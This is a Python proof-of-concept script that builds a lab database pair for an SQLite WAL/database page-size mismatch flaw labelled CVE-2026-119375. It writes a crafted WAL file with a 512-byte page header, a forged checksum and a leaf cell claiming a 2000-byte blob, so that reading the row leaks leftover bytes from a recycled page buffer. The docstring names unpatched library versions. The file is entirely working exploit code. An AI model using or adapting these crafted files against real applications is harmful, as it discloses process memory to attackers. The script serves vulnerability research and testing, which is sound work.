#!/usr/bin/env python3
"""Build the CVE-2026-119375 (WAL/DB page-size mismatch) lab DB pair.

  walpoc.db      : 4096-byte page WAL-mode database: t(b BLOB) [rootpage 2] + prime(b)
  walpoc.db-wal  : crafted WAL, header page size 512, one commit frame for page 2 whose
                   table-leaf cell claims a 2000-byte local blob (only the first 496 blob
                   bytes fit in the 512-byte frame; the 1504-byte tail comes from the
                   recycled pager page buffer)

Fixed upstream 2026-08-16/17 (f9b4ee369557c36c / e5bf119821f2), absent from 3.53.0 and
from Apple libsqlite3 27.3 (source-id 2026-04-09).
"""
import struct
import subprocess
import sys
import os

WITNESS = b"WITNESS_WAL_LEAK!"          # 18 bytes
NREP = 222                              # 222 * 18 bytes = 3996 (one row per 4096-byte page)


def cksum(data, s1=0, s2=0):
    """walChecksumBytes(native=1) on x86_64 little-endian (SQLite uses native u32 words)."""
    assert len(data) % 8 == 0
    for i in range(0, len(data), 8):
        a, b = struct.unpack("<II", data[i:i + 8])
        s1 = (s1 + a + s2) & 0xFFFFFFFF
        s2 = (s2 + b + s1) & 0xFFFFFFFF
    return s1, s2


def varint(n):
    if n <= 0x7F:
        return bytes([n])
    groups = []
    while n:
        groups.append(n & 0x7F)
        n >>= 7
    groups.reverse()
    return bytes([0x80 | g for g in groups[:-1]] + [groups[-1]])


def run_cli(cli, db, sql):
    p = subprocess.run([cli, db], input=sql.encode(), capture_output=True)
    if p.returncode != 0:
        sys.stderr.write(p.stdout.decode(errors="replace") + p.stderr.decode(errors="replace"))
        raise SystemExit("cli failed rc=%d" % p.returncode)
    return p.stdout.decode(errors="replace")


def build(cli, outdb, witness=True, prime_first=False, prime_rows=48, cache=None):
    for suf in ("", "-wal", "-shm"):
        if os.path.exists(outdb + suf):
            os.remove(outdb + suf)
    w = WITNESS.hex().upper()
    witness_sql = "unhex(replace(hex(zeroblob(%d)),'00','%s'))" % (NREP, w)
    t_sql = "CREATE TABLE t(b BLOB);\nINSERT INTO t VALUES(x'00');\n"
    p_sql = ("CREATE TABLE prime(b BLOB);\n"
             "WITH RECURSIVE c(i) AS (SELECT 1 UNION ALL SELECT i+1 FROM c WHERE i<%d) "
             "INSERT INTO prime SELECT %s FROM c;\n"
             % (prime_rows, witness_sql if witness else "randomblob(4000)"))
    sql = (
        "PRAGMA page_size=4096;\n"
        "PRAGMA auto_vacuum=NONE;\n"
        "PRAGMA journal_mode=WAL;\n"
        + (p_sql + t_sql if prime_first else t_sql + p_sql)
        + "PRAGMA wal_checkpoint(TRUNCATE);\n"
    )
    if cache:
        sql += "PRAGMA default_cache_size=%d;\nPRAGMA wal_checkpoint(TRUNCATE);\n" % cache
    run_cli(cli, outdb, sql)
    out = run_cli(cli, outdb,
                  "SELECT rootpage FROM sqlite_schema WHERE name='t';\n"
                  "PRAGMA page_count;\n")
    vals = [int(x) for x in out.split() if x.strip().lstrip('-').isdigit()]
    root_t, npage = vals[0], vals[1]
    # close connection: cli exits. remove sidecars created by our own checkpoint
    for suf in ("-wal", "-shm"):
        if os.path.exists(outdb + suf):
            os.remove(outdb + suf)

    # ---- crafted WAL ---------------------------------------------------
    WAL_MAGIC = 0x377F0682          # little-endian checksums (native on x86_64)
    WAL_VERSION = 3007000
    SZPAGE = 512
    salt1 = int.from_bytes(b"ABRA", "big")
    salt2 = int.from_bytes(b"XAS!", "big")
    hdr = struct.pack(">IIIIII", WAL_MAGIC, WAL_VERSION, SZPAGE, 0, salt1, salt2)
    c1, c2 = cksum(hdr)
    hdr += struct.pack(">II", c1, c2)

    # 4096-byte pager page (only the first 512 bytes are in the frame)
    page = bytearray(4096)
    page[0] = 0x0D                 # table leaf
    page[1:3] = struct.pack(">H", 0)      # first freeblock
    page[3:5] = struct.pack(">H", 1)      # 1 cell
    page[5:7] = struct.pack(">H", 10)     # cell content start = 10
    page[7] = 0                     # fragmented free bytes
    page[8:10] = struct.pack(">H", 10)    # cell pointer 0 -> 10
    blob = b"Q" * 2000
    rec = b"\x03" + varint(12 + 2 * len(blob)) + blob
    cell = varint(len(rec)) + b"\x01" + rec
    page[10:10 + len(cell)] = cell
    assert 10 + len(cell) <= 4096

    frame_hdr8 = struct.pack(">II", root_t, npage)  # pgno=rootpage(t), db size after commit
    c1, c2 = cksum(frame_hdr8, c1, c2)
    c1, c2 = cksum(bytes(page[:SZPAGE]), c1, c2)
    frame = frame_hdr8 + struct.pack(">IIII", salt1, salt2, c1, c2) + bytes(page[:SZPAGE])
    with open(outdb + "-wal", "wb") as f:
        f.write(hdr + frame)
    return dict(db=outdb, root_t=root_t, npage=npage, wal_size=len(hdr) + len(frame),
                frame_cksum=(c1, c2), cell_end=10 + len(cell))


if __name__ == "__main__":
    cli, outdb = sys.argv[1], sys.argv[2]
    prime_first = "--prime-first" in sys.argv
    rows = 48
    for a in sys.argv:
        if a.startswith("--rows="):
            rows = int(a.split("=")[1])
    print(build(cli, outdb, prime_first=prime_first, prime_rows=rows))
